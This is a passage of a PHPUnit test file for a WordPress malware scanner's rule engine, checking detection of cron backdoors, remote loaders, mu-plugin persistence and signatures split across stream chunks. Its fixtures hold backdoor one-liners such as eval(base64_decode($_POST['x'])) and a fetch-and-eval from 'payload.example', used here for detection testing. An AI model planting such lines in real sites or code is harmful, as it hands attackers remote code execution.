            self::assertSame(['wp-content/uploads/a.php'], $repository->rescan);
            // A recheck in the dashboard accepts only a complete result.
            $stream = (new ScanRuleEngine())->evaluateFileStreamProgress(['path' => 'wp-content/uploads/a.php', 'content_stream_path' => $path]);
            self::assertFalse($stream['complete']);
            $GLOBALS['shieldx_slow_engine'] = false;
            $stream = (new ScanRuleEngine())->evaluateFileStreamProgress(['path' => 'wp-content/uploads/a.php', 'content_stream_path' => $path]);
            self::assertTrue($stream['complete']);
        } finally {
            foreach (new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator($root, \FilesystemIterator::SKIP_DOTS), \RecursiveIteratorIterator::CHILD_FIRST) as $item) {
                $item->isDir() ? rmdir((string) $item) : unlink((string) $item);
            }
            rmdir($root);
        }
    }

    /** @return array<int,string> */
    private function commandRules(string $code): array
    {
        return array_column((new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/a.php', 'contents' => $code]), 'rule_id');
    }

    public function testMaliciousCronRegistrationCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "cron_aabbccddeeff"); add_action("cron_aabbccddeeff", function () { eval($_POST["payload"]); });',
        ]);

        self::assertContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testBoundedSuspiciousCronHookNameCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "malware");',
        ]);

        self::assertContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousCronHookNameOutsideBoundedCallDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "example_cleanup", ["note" => "' . str_repeat('x', 161) . ' malware"]);',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testLegitimatePluginCronAndHttpApiDoesNotCreateMaliciousCronIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "daily", "example_daily_cleanup"); add_action("example_daily_cleanup", ["Example_Cleanup", "run"]); $response = wp_remote_get("https://api.wordpress.org/plugins/info/1.2/");',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
        self::assertNotContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testRemoteLoaderCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/loader.php',
            'contents' => '<?php $code = file_get_contents("https://payload.example/cache.txt"); eval($code);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testVariableFunctionExecutionCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/router.php',
            'contents' => '<?php $fn = $_REQUEST["action"]; $fn($_REQUEST["payload"]);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-011', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousMuPluginPersistenceCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/mu-plugins/cache-loader.php',
            'contents' => '<?php add_action("init", function () { eval(base64_decode($_POST["x"])); });',
        ]);

        self::assertContains('SX-SCAN-PERSISTENCE-001', array_column($issues, 'rule_id'));
    }

    public function testTrustedWordPressCompatibilityFileDoesNotCreateObfuscationIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-includes/class-snoopy.php',
            'contents' => '<?php echo chr(65).chr(66).chr(67).chr(68).chr(69).chr(70).chr(71).chr(72);',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-003', array_column($issues, 'rule_id'));
    }

    public function testRetiredFalsePositivePathsAreListedForCleanup(): void
    {
        $paths = (new ScanRuleEngine())->retiredFalsePositivePaths();

        self::assertContains('wp-includes/js/plupload/wp-plupload.js', $paths);
        self::assertContains('wp-includes/class-snoopy.php', $paths);
    }

    public function testPublicDisclosureFilesCreateLowIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'readme.html',
            'contents' => '<html>WordPress</html>',
        ]);

        self::assertSame('SX-SCAN-DISCLOSURE-001', $issues[0]['rule_id']);
        self::assertSame('low', $issues[0]['severity']);
    }

    public function testCleanFileDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/style.css',
            'contents' => 'body { color: #111; }',
        ]);

        self::assertSame([], $issues);
    }

    public function testScanFilesAggregatesIssueCounts(): void
    {
        $result = (new ScanRuleEngine())->scanFiles([
            ['path' => 'license.txt', 'contents' => 'license'],
            ['path' => 'wp-content/themes/site/style.css', 'contents' => 'body {}'],
        ]);

        self::assertSame(2, $result['files_total']);
        self::assertSame(2, $result['files_scanned']);
        self::assertCount(1, $result['issues']);
        self::assertSame(ScanRuleEngine::ENGINE_VERSION, $result['engine_version']);
    }

    public function testExpiredStreamDeadlineStillAdvancesOneBoundedChunk(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'shieldx-stream-');
        self::assertIsString($path);
        file_put_contents($path, str_repeat(' ', 800000));
        $file = ['path' => 'wp-content/plugins/example/large.php', 'content_stream_path' => $path];
        $engine = new ScanRuleEngine();

        try {
            $offset = 0;
            for ($batch = 0; $batch < 5; $batch++) {
                $result = $engine->evaluateFileStreamProgress($file, microtime(true) - 1, $offset);
                self::assertGreaterThan($offset, $result['next_offset']);
                self::assertLessThanOrEqual(262144, $result['next_offset'] - $offset);
                $offset = $result['next_offset'];
                if ($result['complete']) {
                    break;
                }
            }
            self::assertTrue($result['complete']);
            self::assertSame(800000, $offset);
        } finally {
            unlink($path);
        }
    }

    public function testMissingStreamCannotCompleteInspection(): void
    {
        $file = ['path' => 'example.php', 'content_stream_path' => __DIR__ . '/missing-stream'];
        $result = (new ScanRuleEngine())->evaluateFileStreamProgress($file);
        self::assertFalse($result['complete']);
        self::assertTrue($result['read_failed']);
    }

    public function testStreamResumeDetectsSignatureAcrossTheByteCursor(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'shieldx-stream-');
        self::assertIsString($path);
        $signature = '<?php eval(base64_decode($_POST["x"]));';
        file_put_contents($path, str_repeat(' ', 262144 - 15) . $signature . str_repeat(' ', 262144));
        $file = ['path' => 'wp-content/plugins/example/large.php', 'content_stream_path' => $path];
        $engine = new ScanRuleEngine();

        try {
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            self::assertSame(262144, $first['next_offset']);
            $second = $engine->evaluateFileStreamProgress($file, microtime(true) - 1, $first['next_offset']);
            self::assertGreaterThan($first['next_offset'], $second['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-001', array_column($second['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }
}
